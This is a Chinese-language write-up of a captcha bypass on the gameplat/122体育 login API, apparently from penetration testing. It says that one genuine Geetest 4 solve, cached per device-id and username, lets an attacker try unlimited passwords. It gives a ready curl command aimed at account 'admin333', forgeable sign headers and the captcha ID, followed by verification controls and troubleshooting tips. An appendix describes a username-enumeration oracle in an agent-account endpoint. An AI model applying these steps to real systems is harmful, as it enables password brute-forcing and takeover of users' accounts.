# gameplat / 122体育 登录极验4「设备ID+用户名」粒度放行缓存 → 免验证码无限试口令

## 结论
`POST /api/auth/v2/sign_in` 的极验4（GT4）二次校验结果被服务端按 **device-id + username** 缓存。
用一次真实解通的四字段把某个账号「claim」一次后，同一 device-id 对该账号的后续登录请求
即使 `lot_number` / `captcha_output` / `pass_token` / `gen_time` 缺失、为空串或为垃圾串，
也直接进入业务层（返回「账号密码错误」而不是极验错误码 **20003**）。

`device-id` 是客户端完全可控的请求头，复用同一个值即可长期免费；因此对已确认存在的账号，
验证码已实质失去反爆破作用，可做稳定高速口令审计。

## 前置条件
- 目标为 gameplat/122体育 系（接口前缀 `/api/`，前端 5.3.0-RELEASE ~ 5.6.9.7）。
- 能直连后端（不要经代理，代理页会造成假 200）。
- **必须能真实解通一次极验4**：加载 `https://<host>/config/initGeetest4.js`，
  `captcha_id = 3eb3e8b44eb91c0cac53dc2ba89f6bce`，用 headless chromium + 轨迹/图像识别。
- 从前端主 chunk 取 RSA-1024 公钥（`MIGfMA0GCS...`），用于口令加密。

## 请求格式
```
POST /api/auth/v2/sign_in HTTP/1.1
Host: <host>
Content-Type: application/x-www-form-urlencoded
device-id: <D>                 # 任意固定串，缓存键之一
client-type: web
version: 5.3.0-RELEASE         # 与前端一致
timestamp: <epoch_ms>
sign: <16 位 hex>              # 任意 16 位 hex 可通过
Xign: <RSA-1024(epoch)>        # 用前端公钥加密时间戳

username=admin333&password=<RSA1024(明文口令)>&dialCode=86
&lot_number=<真实>&captcha_output=<真实>&pass_token=<真实>&gen_time=<真实>
&geeToken=FAKE
```

### 步骤 1 — claim（真实解通一次）
用真实取得的极验四字段提交一次。结果：
```
HTTP 200 {"code":400,"succeed":false,"message":"账号密码错误!!"}
```
`code=400`（而非 `20003`）说明极验已通过、进入业务层。

### 步骤 2 — 复用（免验证码试口令）
保持同一 `device-id: D`、同一 `username`，**去掉全部极验四字段**（或填空串 / `GARBAGE_xxx`），
只换密码：
```bash
curl -sk --noproxy '*' -X POST 'https://<host>/api/auth/v2/sign_in' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H "device-id: $D" -H 'client-type: web' -H 'version: 5.3.0-RELEASE' \
  -H 'sign: 0123456789abcdef' -H "Xign: $XIGN" \
  --data-urlencode "username=admin333" \
  --data-urlencode "password=$RSA_PWD" \
  --data 'dialCode=86&geeToken=FAKE'
```
**判据**：返回 `200 code=400 「账号密码错误!!」` 而非 `20003`。
连续多条不同口令全部如此 ⇒ 可无限试。

### 步骤 3 — 三条阴性对照（缺一不可，否则可能是全局关闭极验）
1. 换 `username`（另一账号），不带四字段 → 应回 `code=20003`；
2. 换一个全新随机 `device-id`，同一账号不带四字段 → 应回 `code=20003`；
3. 未 claim 时，四字段传垃圾/空/缺省 → 应回 `code=20003`。

三条全部符合，才能判定为「按 device-id+用户名 粒度缓存放行」。

## 错误码判读
| 回显 | 含义 |
|---|---|
| `code=20003` + `data` 为 RSA 密文 | 极验门禁未过（未 claim / 换了设备 / 换了用户名） |
| `code=400` 「账号密码错误!!」 | 极验通过，业务层口令校验失败 → 可继续试 |
| 参数类错误 | timestamp / Xign / 版本头缺失或格式不对 |

口令错与账号不存在回显相同，**没有存在性 oracle**，只能对已知账号做口令审计。

## 失败时常见原因
- 口令没做 RSA-1024 加密或加密错误。
- 每次请求随机 `device-id`（缓存键含设备，等于每次重新要验证码）。
- 用用户名大小写变体（`Admin333`）会被当作不同键 → 回 20003。
- 走代理 / CDN 拿到代理页或缓存页，出现假 200。
- 极验四字段本身是伪造的（没真实解通），第一步就不会进入业务层。

## 附带：/api/agent/member/addChild 写面判据（同任务实证）
```
POST /api/agent/member/addChild
Authorization: Bearer <普通会员 token>
client-type: web / version: 5.6.9.7 / timestamp / sign: <16 hex> / Xign: <RSA(epoch)>
Content-Type: application/x-www-form-urlencoded

account=<用户名>&password=<RSA1024 base64 密文>&realName=<中文姓名>
```
- 无代理资格令牌（`userType=M`、`agentLevel=null`）提交仍回
  `HTTP 200 <Result><code>0</code><message>操作成功</message><data>true</data>...`。
- 但同命名空间所有代理读接口
  `/api/agent/member/info`、`/pageChild`、`/teamMemberPage`、`/api/agent/home/teamDetails`
  一律回 `code=400「推广账号未绑定有效代理账号」`。
- `account` 填自身（已存在）→ `code=400「用户名已存在」`；
  重复提交同名、超短名（如 `ab`）→ 仍 `code=0` ⇒ **写接口对无资格账号是静默 no-op**，
  不能作为越权建号结论，但「存在即通过校验」的调用链已实证，可作跨账号用户名枚举 oracle。
- 参数口径：用户名字段是 `account`（不是 username/userName）；
  口令明文 → 「数据无法解密」，必须 RSA1024 加密；`realName` 非中文 → 「请输入中文真实姓名！」；
  JSON body → 「数据无法解密」，只吃 form-urlencoded。
- 未证实：因读接口被业务层拦住，无法用第二会话回读确认下级账号是否真实创建；未触碰任何资金写参数。